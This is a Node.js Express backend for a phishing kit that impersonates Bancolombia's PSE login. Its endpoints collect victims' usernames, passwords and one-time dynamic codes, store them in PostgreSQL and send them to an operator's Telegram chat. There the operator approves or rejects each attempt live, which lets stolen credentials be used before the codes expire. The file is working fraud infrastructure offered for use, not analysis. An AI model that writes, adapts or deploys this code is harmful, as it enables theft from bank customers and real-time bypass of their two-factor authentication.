require('dotenv').config();
const express = require('express');
const { Pool } = require('pg');
const { TelegramBot } = require('node-telegram-bot-api');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors()); 

// --- CONFIGURACIÓN DE POSTGRESQL ---
const pool = new Pool({
    connectionString: process.env.DATABASE_URL, 
    ssl: { rejectUnauthorized: false } 
});

// --- CONFIGURACIÓN DE TELEGRAM (desde variables de entorno) ---
const TELEGRAM_TOKEN = process.env.TELEGRAM_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

if (!TELEGRAM_TOKEN || !CHAT_ID) {
    console.error('❌ Faltan variables de entorno: TELEGRAM_TOKEN y/o TELEGRAM_CHAT_ID');
    process.exit(1);
}

// 🔥 Polling activado (no webhook)
const bot = new TelegramBot(TELEGRAM_TOKEN, { polling: true });

// --- ENDPOINT 1: LOGIN INICIAL (usuario + clave) ---
app.post('/api/login', async (req, res) => {
    const { usuario, clave } = req.body;

    try {
        const query = `
            INSERT INTO intentos_login (usuario, clave, estado, fecha) 
            VALUES ($1, $2, 'pendiente', NOW()) 
            RETURNING id;
        `;
        const result = await pool.query(query, [usuario, clave]);
        const intentoId = result.rows[0].id;

        const mensaje = `🚨 *Nuevo Intento PSE Bancolombia*\n\n👤 *Usuario:* ${usuario}\n🔑 *Clave:* ${clave}\n\n¿Aprobar acceso?`;
        
        const msg = await bot.sendMessage(CHAT_ID, mensaje, {
            parse_mode: 'Markdown',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: '✅ Aceptar', callback_data: `accept_${intentoId}` },
                        { text: '❌ Rechazar', callback_data: `reject_${intentoId}` }
                    ]
                ]
            }
        });

        await pool.query('UPDATE intentos_login SET mensaje_telegram_id = $1 WHERE id = $2', [msg.message_id, intentoId]);

        res.json({ success: true, intentoId: intentoId });

    } catch (error) {
        console.error("Error en login:", error);
        res.status(500).json({ success: false, message: "Error en el servidor" });
    }
});

// --- ENDPOINT 2: RECIBIR CLAVE DINÁMICA ---
app.post('/api/dinamica', async (req, res) => {
    const { intento_id, clave_dinamica } = req.body;

    if (!intento_id || !clave_dinamica) {
        return res.status(400).json({ success: false, message: 'Datos incompletos' });
    }

    try {
        // Actualizamos el mismo intento con la clave dinámica y lo ponemos en pendiente otra vez
        await pool.query(
            'UPDATE intentos_login SET clave = $1, estado = $2 WHERE id = $3',
            [clave_dinamica, 'pendiente', intento_id]
        );

        // Buscamos el usuario original para mostrarlo en el mensaje
        const resUser = await pool.query('SELECT usuario FROM intentos_login WHERE id = $1', [intento_id]);
        const usuarioOriginal = resUser.rows[0]?.usuario || '—';

        const mensaje = `🔐 *Clave Dinámica Recibida*\n\n👤 *Usuario:* ${usuarioOriginal}\n🔢 *Clave Dinámica:* \`${clave_dinamica}\`\n\n¿Aprobar acceso?`;

        const msg = await bot.sendMessage(CHAT_ID, mensaje, {
            parse_mode: 'Markdown',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: '✅ Aceptar', callback_data: `accept_${intento_id}` },
                        { text: '❌ Rechazar', callback_data: `reject_${intento_id}` }
                    ]
                ]
            }
        });

        await pool.query('UPDATE intentos_login SET mensaje_telegram_id = $1 WHERE id = $2', [msg.message_id, intento_id]);

        res.json({ success: true, intentoId: intento_id });

    } catch (error) {
        console.error('Error en /api/dinamica:', error);
        res.status(500).json({ success: false, message: 'Error en el servidor' });
    }
});

// --- ENDPOINT 3: VERIFICAR ESTADO (Polling del Front) ---
app.get('/api/status/:id', async (req, res) => {
    try {
        const { id } = req.params;
        const result = await pool.query('SELECT estado FROM intentos_login WHERE id = $1', [id]);
        
        if (result.rows.length === 0) {
            return res.status(404).json({ estado: 'no_encontrado' });
        }
        res.json({ estado: result.rows[0].estado }); 
    } catch (error) {
        res.status(500).json({ error: 'Error de BD' });
    }
});

// --- MANEJO DE BOTONES POR POLLING ---
bot.on('callback_query', async (callbackQuery) => {
    const data = callbackQuery.data; 
    const chatId = callbackQuery.message.chat.id;
    const messageId = callbackQuery.message.message_id;
    const [accion, id] = data.split('_');

    try {
        const nuevoEstado = accion === 'accept' ? 'aceptado' : 'rechazado';
        await pool.query('UPDATE intentos_login SET estado = $1 WHERE id = $2', [nuevoEstado, id]);

        let textoOriginal = callbackQuery.message.text;
        let textoActualizado = `${textoOriginal}\n\n---\n${nuevoEstado === 'aceptado' ? '✅ *ACEPTADO*' : '❌ *RECHAZADO*'}`;
        
        await bot.editMessageText(textoActualizado, {
            chat_id: chatId,
            message_id: messageId,
            parse_mode: 'Markdown',
            reply_markup: { inline_keyboard: [] }
        });

        await bot.answerCallbackQuery(callbackQuery.id, { text: `Acceso ${nuevoEstado}` });

    } catch (error) {
        console.error("Error procesando callback:", error);
        bot.answerCallbackQuery(callbackQuery.id, { text: "Este intento ya fue procesado o expiró." }).catch(()=>{});
    }
});

// Iniciar servidor
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Backend corriendo en puerto ${PORT}`);
    console.log('🔄 Bot de Telegram en modo polling');
});
